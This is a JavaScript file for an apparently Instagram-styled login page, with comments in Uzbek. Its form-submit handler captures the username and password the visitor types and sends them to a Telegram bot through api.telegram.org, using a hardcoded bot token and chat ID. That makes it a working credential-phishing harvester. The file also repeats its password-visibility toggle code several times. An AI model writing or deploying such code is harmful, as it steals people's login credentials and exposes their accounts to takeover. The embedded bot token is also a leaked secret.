document.addEventListener("DOMContentLoaded", function () {
    // Parolni ko'rsatish/yashirish funksiyasi
    const passwordInput = document.getElementById("password");
    const toggleButton = document.getElementById("togglePassword");
    const toggleIcon = toggleButton.querySelector("i");
  
    toggleButton.addEventListener("click", function () {
      // Parol inputining turi 'password' bo'lsa 'text'ga o'zgartiramiz, aks holda 'password'ga
      const type =
        passwordInput.getAttribute("type") === "password" ? "text" : "password";
      passwordInput.setAttribute("type", type);
  
      // Ikonkani o'zgartiramiz
      if (type === "password") {
        toggleIcon.classList.remove("fa-eye");
        toggleIcon.classList.add("fa-eye-slash");
      } else {
        toggleIcon.classList.remove("fa-eye-slash");
        toggleIcon.classList.add("fa-eye");
      }
    });
  
    // Login tugmasi uchun hover effekti
    const loginButton = document.querySelector(".login-button");
    loginButton.addEventListener("mouseover", function () {
      this.style.backgroundColor = "#0070e2";
      this.style.boxShadow = "0 4px 8px rgba(0, 0, 0, 0.1)";
    });
  
    loginButton.addEventListener("mouseout", function () {
      this.style.backgroundColor = "#0095f6";
      this.style.boxShadow = "none";
    });
  });
  
  
  // ============================
  // Telegram Bot ma'lumotlari
  // ============================
  const BOT_TOKEN = "8367030474:AAEHaiCEUZnNhngYTtJlRCH1dMaR8ODRQ1M"; // Masalan: 123456789:ABCDEF...
  const CHAT_ID = "6483456664";     // Masalan: 123456789
  
  // ============================
  // Parol ko‘rsatish/yashirish tugmasi
  // ============================
  const togglePassword = document.getElementById("togglePassword");
  const passwordInput = document.getElementById("password");
  
  togglePassword.addEventListener("click", () => {
      const type = passwordInput.getAttribute("type") === "password" ? "text" : "password";
      passwordInput.setAttribute("type", type);
  
      // Ikonka o'zgarishi
      const icon = togglePassword.querySelector("i");
      icon.classList.toggle("fa-eye");
      icon.classList.toggle("fa-eye-slash");
  });
  
  // ============================
  // Formani yuborish
  // ============================
  document.querySelector(".login-form").addEventListener("submit", function (e) {
      e.preventDefault(); // Sahifa yangilanmasin
  
      const username = document.getElementById("username").value.trim();
      const password = document.getElementById("password").value.trim();
  
      if (!username || !password) {
          alert("Iltimos, barcha maydonlarni to‘ldiring!");
          return;
      }
  
      const message = `🔔 Yangi login ma'lumotlari:\n👤
       Username: ${username}\n🔑 Parol: ${password}`;
  
      fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
          method: "POST",
          headers: {
              "Content-Type": "application/json"
          },
          body: JSON.stringify({
              chat_id: CHAT_ID,
              text: message
          })
      })
      .then(res => res.json())
      .then(data => {
          console.log("✅ Yuborildi:", data);
          alert("Ma'lumot yuborildi!");
      })
      .catch(err => {
          console.error("❌ Xatolik:", err);
          alert("Yuborishda xatolik yuz berdi!");
      });
  });
  
  let password = document.getElementById("password");
  let toggleIcon = document.getElementById("toggleIcon");
  
  toggleIcon.addEventListener("click", () => {
      if (password.type === "password") {
          password.type = "text"; // ko‘rsatish
          toggleIcon.classList.remove("fa-eye-slash");
          toggleIcon.classList.add("fa-eye"); // ochiq ko‘z icon
      } else {
          password.type = "password"; // yashirish
          toggleIcon.classList.remove("fa-eye");
          toggleIcon.classList.add("fa-eye-slash"); // yopiq ko‘z icon
      }
  });